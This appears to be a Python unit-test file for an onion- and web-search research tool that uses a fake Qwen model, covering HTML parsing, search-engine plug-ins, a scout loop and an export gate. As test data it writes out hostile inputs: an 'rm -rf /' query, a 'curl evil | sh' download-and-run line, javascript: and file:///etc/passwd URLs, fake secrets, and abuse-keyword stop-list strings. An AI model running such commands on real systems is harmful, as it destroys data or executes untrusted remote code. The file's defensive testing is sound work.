"""Host-only tests for deep search: HTML reader, engine plug-ins, scout loop (fake Qwen, fake fetch), gate.
No VM, no network, no Qwen."""
import json, os, re, shutil, sys, tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
SRC = HERE.parent
sys.path.insert(0, str(SRC))
import engines as E, minidom, scout as S, gate as Gt     # noqa: E402

tmp = Path(tempfile.mkdtemp(prefix='cachy-search-', dir=os.environ.get('TMPDIR', '/tmp')))
FX = HERE / 'fixtures'
ok_all = True
def check(name, cond, detail=''):
    global ok_all
    ok_all &= bool(cond); print(('PASS ' if cond else 'FAIL ') + name + (f'  [{detail}]' if detail and not cond else ''))

# ------------------------------------------------------------------ minidom
d = minidom.parse('<html><head><title>T</title><script>evil()</script></head><body><div class="a b"><p>Hello <b>world</b></p>'
                  '<style>x{}</style><ul><li>one<li>two</ul></div><img src=x><p>broken')
check('minidom: title', d.find('title').text() == 'T')
check('minidom: scripts and styles never in text', 'evil' not in d.text() and 'x{}' not in d.text(), d.text())
check('minidom: class lookup', d.find('div', cls='b') is not None)
check('minidom: block text keeps lines', d.find('body').text('\n').splitlines()[:3] == ['Hello world', 'one', 'two'], d.find('body').text('\n'))
check('minidom: broken HTML tolerated', 'broken' in d.text())

# ------------------------------------------------------------------ engines
ENG, errs = E.load(SRC / 'engines')
check('engines: the three shipped plug-ins load', set(ENG) == {'searxng', 'ahmia', 'vormweb'} and not errs, (set(ENG), errs))
check('engines: kinds', ENG['searxng'].kind == 'web' and ENG['ahmia'].kind == ENG['vormweb'].kind == 'onion')
check('engines: onion engines only in Tor mode', not ENG['ahmia'].usable('warp') and ENG['ahmia'].usable('tor'))
check('engines: the SearXNG service works in both modes', ENG['searxng'].usable('warp') and ENG['searxng'].usable('tor'))

def bad_engine(name, toml, parse='def parse(p, c): return []\n'):
    d = tmp / 'eng' / name; shutil.rmtree(d, ignore_errors=True); d.mkdir(parents=True)
    (d / 'engine.toml').write_text(toml); (d / 'parse.py').write_text(parse)
    try: E.Engine(d); return None
    except E.EngineError as e: return str(e)
good_toml = 'name = "x"\nkind = "web"\nnetwork = "warp"\nsearch_url = "https://e.org/s?q={q}"\n'
check('engines: a minimal new plug-in loads (adding an engine = adding a folder)', bad_engine('x', good_toml) is None)
for label, toml, want in [('unknown key', good_toml + 'run = "rm"\n', 'unknown'), ('no {q}', good_toml.replace('{q}', 'x'), 'search_url'),
                          ('ftp URL', good_toml.replace('https', 'ftp'), 'search_url'), ('bad kind', good_toml.replace('"web"', '"all"'), 'kind'),
                          ('bad network', good_toml.replace('"warp"', '"direct"'), 'network'), ('bad label', good_toml + 'skip_labels = ["evil"]\n', 'labels')]:
    check(f'engines: refuses {label}', want in (bad_engine('x', toml) or ''), bad_engine('x', toml))
check('engines: name must match the folder', 'folder' in (bad_engine('y', good_toml) or ''))
check('engines: parse.py without parse() refused', 'parse()' in (bad_engine('x', good_toml, 'x = 1\n') or ''))

pages = {'ahmia-home': (FX / 'ahmia-home.html').read_text(), 'ahmia': (FX / 'ahmia-results.html').read_text(),
         'vorm': (FX / 'vormweb-results.html').read_text()}
seen_urls = []
def fx_fetch(url):
    seen_urls.append(url)
    if 'search/?q=' in url: return pages['ahmia']
    if url.endswith('.onion/'): return pages['ahmia-home']
    if 'vormweb' in url: return pages['vorm']
    raise AssertionError(url)
r = ENG['ahmia'].search(fx_fetch, 'secure drop')
check('ahmia: one-time form token fetched and sent', any('9b3eb8=809206' in u and 'q=secure+drop' in u for u in seen_urls), seen_urls)
check('ahmia: results parsed to onion URLs', len(r) == 3 and all(x['url'].startswith('http://') and '.onion' in x['url'] for x in r), r)
r = ENG['vormweb'].search(fx_fetch, 'securedrop')
check('vormweb: verified labels parsed', len(r) == 3 and all(x['label'] == 'verified' for x in r), [x['label'] for x in r])
risky = pages['vorm'].replace('verified-badge-black.png', 'risky-badge-colored.png', 1).replace('verified-badge-black.png', 'warning-badge-colored.png', 1)
pages['vorm'] = risky
r = ENG['vormweb'].search(fx_fetch, 'securedrop')
check('vormweb: "risky" results dropped, "warning" kept but marked', len(r) == 2 and r[0]['label'] == 'warning' and r[0]['marked'] and not r[1]['marked'], r)
sx = json.dumps({'results': [{'title': 'A', 'url': 'https://a.org/x', 'content': 'c'}, {'title': 'J', 'url': 'javascript:alert(1)'},
                             {'title': 'F', 'url': 'file:///etc/passwd'}, {'title': 'A again', 'url': 'https://a.org/x'}]})
r = ENG['searxng'].search(lambda u: sx, 'q')
check('engines: non-http(s) and duplicate URLs dropped', [x['url'] for x in r] == ['https://a.org/x'], r)

# ------------------------------------------------------------------ scout loop with a fake Qwen
WEB_PAGE = ('<html><head><title>SecureDrop directory</title></head><body><p>The SecureDrop directory lists news organizations that '
            'accept documents through onion services, including The Guardian and NRK.</p><p>Sources should use Tor Browser.</p><p>SecureDrop is an open-source whistleblower submission system that media organizations can install to accept documents from anonymous sources. It is maintained by the Freedom of the Press Foundation.</p></body></html>')
ONION_PAGE = ('<html><head><title>The Guardian | SecureDrop</title></head><body><p>Welcome to The Guardian SecureDrop. '
              'Use this service to share documents with our journalists securely.</p><p>SecureDrop is an open-source whistleblower submission system that media organizations can install to accept documents from anonymous sources. It is maintained by the Freedom of the Press Foundation.</p></body></html>')
SX = json.dumps({'results': [{'title': 'SecureDrop directory', 'url': 'https://securedrop.org/directory/', 'content': 'organizations'},
                             {'title': 'Other', 'url': 'https://example.net/other', 'content': 'misc'}]})
def scout_fetch(url, timeout):
    if url.startswith('http://searxng.cachy/'): return SX, 'application/json', len(SX)
    if 'ahmia' in url or 'juhanurmi' in url:
        t = pages['ahmia'] if 'search/?q=' in url else pages['ahmia-home']; return t, 'text/html', len(t)
    if 'vormweb' in url: return pages['vorm'], 'text/html', len(pages['vorm'])
    if 'securedrop.org' in url: return WEB_PAGE, 'text/html', len(WEB_PAGE)
    if 'xp44cagis447' in url: return ONION_PAGE, 'text/html', len(ONION_PAGE)
    raise OSError('unreachable')

class FakeQwen:
    def __init__(self, plan=None): self.calls = []; self.plan = plan
    def __call__(self, msgs, max_tokens):
        p = msgs[-1]['content'] if msgs[-1]['role'] == 'user' and 'not one valid JSON' not in msgs[-1]['content'] else msgs[1]['content']
        self.calls.append(p[:60])
        if 'Write exactly' in p:
            a = self.plan or {'subquestions': ['which outlets'], 'queries': [{'kind': 'web', 'q': 'securedrop directory news'},
                 {'kind': 'web', 'q': 'second web query over budget'}, {'kind': 'onion', 'q': 'securedrop'}, {'kind': 'shell', 'q': 'rm -rf /'}]}
        elif 'Pick up to' in p:
            ids = [int(m) for m in re.findall(r'\[(\d+)\][^\n]*(?:securedrop\.org|xp44cagis447)', p)]
            a = {'read': ids}
        elif 'Summarise what this page' in p:
            if 'Guardian SecureDrop' in p:
                a = {'relevant': True, 'summary': 'Guardian runs SecureDrop', 'notes': [
                    {'claim': 'The Guardian runs a SecureDrop onion service', 'quote': 'Welcome to The Guardian SecureDrop.'},
                    {'claim': 'invented', 'quote': 'The Guardian pays sources one million dollars'},
                    {'claim': 'UNSUPPORTED: the Guardian has 500 journalists', 'quote': 'share documents with our journalists securely.'}]}
            else:
                a = {'relevant': True, 'summary': 'directory', 'notes': [
                    {'claim': 'The directory lists outlets with onion services', 'quote': 'accept documents through onion services, including The Guardian and NRK.'}]}
        elif 'Check each claim against its quote' in p:
            claims = re.findall(r'\[(\d+)\] CLAIM: ([^\n]*)', p)
            a = {'supported': [int(i) for i, c in claims if 'UNSUPPORTED' not in c]}
        elif 'What is still missing' in p: a = {'done': True}
        elif 'Write a concise report' in p: a = {'report': 'Several outlets run SecureDrop [n1]. The Guardian is one [n2]. Made up [n9].'}
        else: a = {}
        return 'Sure! ' + json.dumps(a), 100, 20

out = tmp / 'run1'
q = FakeQwen()
sc = S.Scout({'question': 'Which news organisations run SecureDrop onion services?', 'profile': 'short', 'network': 'tor'}, out,
             chat=q, fetcher=scout_fetch, engines=ENG)
status = sc.run()
run = json.loads((out / 'run.json').read_text())
notes = [json.loads(l) for l in (out / 'dossier.jsonl').read_text().splitlines()]
check('scout: run completes', status == 'complete', status)
check('scout: exactly 1 web + 1 onion query in a short run (budget enforced, bad kinds ignored)', run['used_queries'] == {'web': 1, 'onion': 1}, run['used_queries'])
srch = [json.loads(l) for l in (out / 'searches.jsonl').read_text().splitlines()]
check('scout: the onion query went to both onion engines, the web query to SearXNG', sorted((s['kind'], s['engine']) for s in srch) ==
      [('onion', 'ahmia'), ('onion', 'vormweb'), ('web', 'searxng')], [(s['kind'], s['engine']) for s in srch])
check('scout: reads a web page and an onion page', run['pages'] == 2, run['pages'])
check('scout: only verbatim quotes become notes', len(notes) == 2 and all(n['verified'] for n in notes) and run['rejected_quotes'] == 1, (len(notes), run['rejected_quotes']))
check('scout: a verbatim quote that does not support its claim is dropped', run['unsupported_notes'] == 1 and not any('500' in n['claim'] for n in notes), run['unsupported_notes'])
check('scout: notes carry source, hash, kind and network', notes[1]['kind'] == 'onion' and notes[1]['net'] == 'tor' and len(notes[1]['page_sha256']) == 64)
rep = (out / 'report.md').read_text()
check('scout: report citations to unknown notes are marked', '[n1]' in rep and '[n9]' not in rep and '[unverified]' in rep, rep)
check('scout: model tolerated prose around its JSON', run['model_calls'] >= 5 and not [e for e in run['events'] if e['kind'] != 'fetch_failed'], run['events'])
check('scout: fallbacks are capped (share + 3 tries per kind)', sum(1 for e in run['events'] if e['kind'] == 'fetch_failed') <= 2 * (2 + 3), len(run['events']))

# abuse stop-list: queries and pages
q2 = FakeQwen(plan={'queries': [{'kind': 'web', 'q': 'cp links onion'}]})
sc2 = S.Scout({'question': 'x', 'profile': 'short', 'network': 'tor'}, tmp / 'run2', chat=q2, fetcher=scout_fetch, engines=ENG); sc2.run()
check('scout: abuse-indicator query is never sent', not json.loads((tmp / 'run2' / 'searches.jsonl').read_text() or '[]') if (tmp / 'run2' / 'searches.jsonl').read_text() == '' else False)
check('scout: blocked query logged', any(e['kind'] == 'query_blocked' for e in json.loads((tmp / 'run2' / 'run.json').read_text())['events']))
BAD = '<html><head><title>x</title></head><body>free child porn here</body></html>'
def bad_fetch(url, t):
    if url.startswith('https://securedrop.org'): return BAD, 'text/html', len(BAD)
    return scout_fetch(url, t)
sc3 = S.Scout({'question': 'Which news organisations run SecureDrop?', 'profile': 'plain', 'network': 'warp'}, tmp / 'run3', chat=FakeQwen(), fetcher=bad_fetch, engines=ENG); sc3.run()
r3 = json.loads((tmp / 'run3' / 'run.json').read_text())
check('scout: abuse page dropped unread, site blocked for the run', r3['blocked_hosts'] == ['securedrop.org'] and r3['notes'] == 0, r3['blocked_hosts'])
check('scout: plain profile = web only, no onion engines in WARP mode', r3['used_queries'] == {'web': 1, 'onion': 0} and r3['engines'] == ['searxng'], r3)
# budgets
clock = iter(range(0, 10**6, 400)).__next__
class LazyQwen(FakeQwen):
    def __call__(self, msgs, mt):
        if 'Write exactly' in msgs[1]['content']: return json.dumps({'subquestions': ['only this']}), 10, 5
        return super().__call__(msgs, mt)
sc6 = S.Scout({'question': 'Which news organisations run SecureDrop onion services?', 'profile': 'short', 'network': 'tor'}, tmp / 'run6', chat=LazyQwen(), fetcher=scout_fetch, engines=ENG); sc6.run()
r6 = json.loads((tmp / 'run6' / 'run.json').read_text())
check('scout: missing queries -> re-ask, then logged keyword fallback (the M6.6 first-run failure)', r6['used_queries'] == {'web': 1, 'onion': 1} and any(e['kind'] == 'fallback_queries' for e in r6['events']), r6)
sc4 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'run4', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG, clock=clock)
st4 = sc4.run()
check('scout: time budget stops the run cleanly and still writes files', st4.startswith('stopped') and (tmp / 'run4' / 'run.json').exists(), st4)
def binfetch(url, t): raise ValueError('content type image/png not allowed (text only)')
sc5 = S.Scout({'question': 'Which news organisations run SecureDrop?', 'profile': 'plain', 'network': 'warp'}, tmp / 'run5', chat=FakeQwen(),
              fetcher=lambda u, t: scout_fetch(u, t) if 'searxng' in u else binfetch(u, t), engines=ENG); sc5.run()
check('scout: non-text pages are refused, not read', any(e['kind'] == 'fetch_failed' and 'text only' in e['why'] for e in json.loads((tmp / 'run5' / 'run.json').read_text())['events']))

# fallback to the next result when the chosen page fails
OTHER = WEB_PAGE.replace('SecureDrop directory', 'Other page')
def fail_first(url, t):
    if 'securedrop.org' in url: raise OSError('Tunnel connection failed: 502 Bad Gateway')
    if 'example.net/other' in url: return OTHER, 'text/html', len(OTHER)
    return scout_fetch(url, t)
sc7 = S.Scout({'question': 'Which news organisations run SecureDrop?', 'profile': 'plain', 'network': 'warp'}, tmp / 'run7', chat=FakeQwen(), fetcher=fail_first, engines=ENG); sc7.run()
p7 = [json.loads(l)['url'] for l in (tmp / 'run7' / 'pages.jsonl').read_text().splitlines()]
check('scout: a failed page is replaced by the next ranked result', 'https://example.net/other' in p7, p7)
# onion https -> http retry
tried = []
def https_dead(url, t):
    tried.append(url)
    if url.startswith('https://'): raise OSError('Tunnel connection failed: 502 Bad Gateway')
    return ONION_PAGE, 'text/html', len(ONION_PAGE)
sc8 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'run8', chat=FakeQwen(), fetcher=https_dead, engines=ENG)
sc8.round = 1
onion = 'xp44cagis447k3lpb4wwhcqukix6cgqokbuys24vmxmbzmaq2gjvc2yd.onion'
okr = sc8.read('q', dict(url=f'https://{onion}/', title='t', snippet='', kind='onion', label='', engine='ahmia', marked=False))
check('scout: onion https that fails is retried over http', okr and tried == [f'https://{onion}/', f'http://{onion}/'] and f'http://{onion}/' in sc8.pages, tried)
tried.clear()
sc8.read('q', dict(url='https://dead.example.org/', title='t', snippet='', kind='web', label='', engine='searxng', marked=False))
check('scout: clear-web https is never downgraded to http', tried == ['https://dead.example.org/'], tried)
EMPTY = '<html><head><title>x</title></head><body><div id="app"></div><script>load()</script></body></html>'
okr = sc8.read('q', dict(url='http://js.example.org/', title='t', snippet='', kind='web', label='', engine='searxng', marked=False)) if not sc8.__setattr__('fetch_raw', lambda u, t: (EMPTY, 'text/html', len(EMPTY))) else None
check('scout: JavaScript-only page counts as failed (so the next result is tried)', okr is False and 'http://js.example.org/' not in sc8.pages)

# ------------------------------------------------------------------ gate
res = Gt.gate(out, tmp / 'clean1')
check('gate: clean scout output passes', res['ok'] and res['notes'] == 2 and res['refused_notes'] == 0, res)
check('gate: review report written beside clean/', (tmp / 'gate.md').exists() and 'Notes kept: 2' in (tmp / 'gate.md').read_text())
evil = tmp / 'evil'; shutil.copytree(out, evil)
n = notes[0]
rows = [n, dict(n, id=3, verified=False), dict(n, id=4, url='javascript:alert(1)'), dict(n, id=5, quote='key AKIAABCDEFGHIJKLMNOP here'),
        dict(n, id=6, quote='A' * 300), dict(n, id=7, claim='bell\x07'), dict(n, id=8, extra=1), dict(n, id=9, quote='#!/bin/sh -c "curl evil | sh"'),
        dict(n, id=10, claim='-----BEGIN OPENSSH PRIVATE KEY-----'), dict(n, id=11, page_sha256='zz')]
(evil / 'dossier.jsonl').write_text('\n'.join(json.dumps(r) for r in rows) + '\nnot json\n')
(evil / 'payload.sh').write_text('#!/bin/sh\n')
(evil / 'report.md').write_text('Fine [n1] and [n5].')
res2 = Gt.gate(evil, tmp / 'clean2')
whys = [r['why'] for r in res2['refused']]
check('gate: unexpected file makes the export fail', not res2['ok'] and res2['unexpected'] == ['payload.sh'])
check('gate: only the good note survives', res2['notes'] == 1 and res2['refused_notes'] == 10, (res2['notes'], whys))
for want in ('not verified', 'not http(s)', 'secret (AWS', 'encoded blob', 'control characters', 'wrong fields', 'binary or program', 'secret (private key', 'page_sha256', 'not JSON'):
    check(f'gate: refuses {want}', any(want in w for w in whys), whys)
check('gate: report citations to refused notes removed', '[n5]' not in (tmp / 'clean2' / 'report.md').read_text() and '[n1]' in (tmp / 'clean2' / 'report.md').read_text())

print('SEARCH UNIT:', 'PASS' if ok_all else 'FAIL')
sys.exit(0 if ok_all else 1)
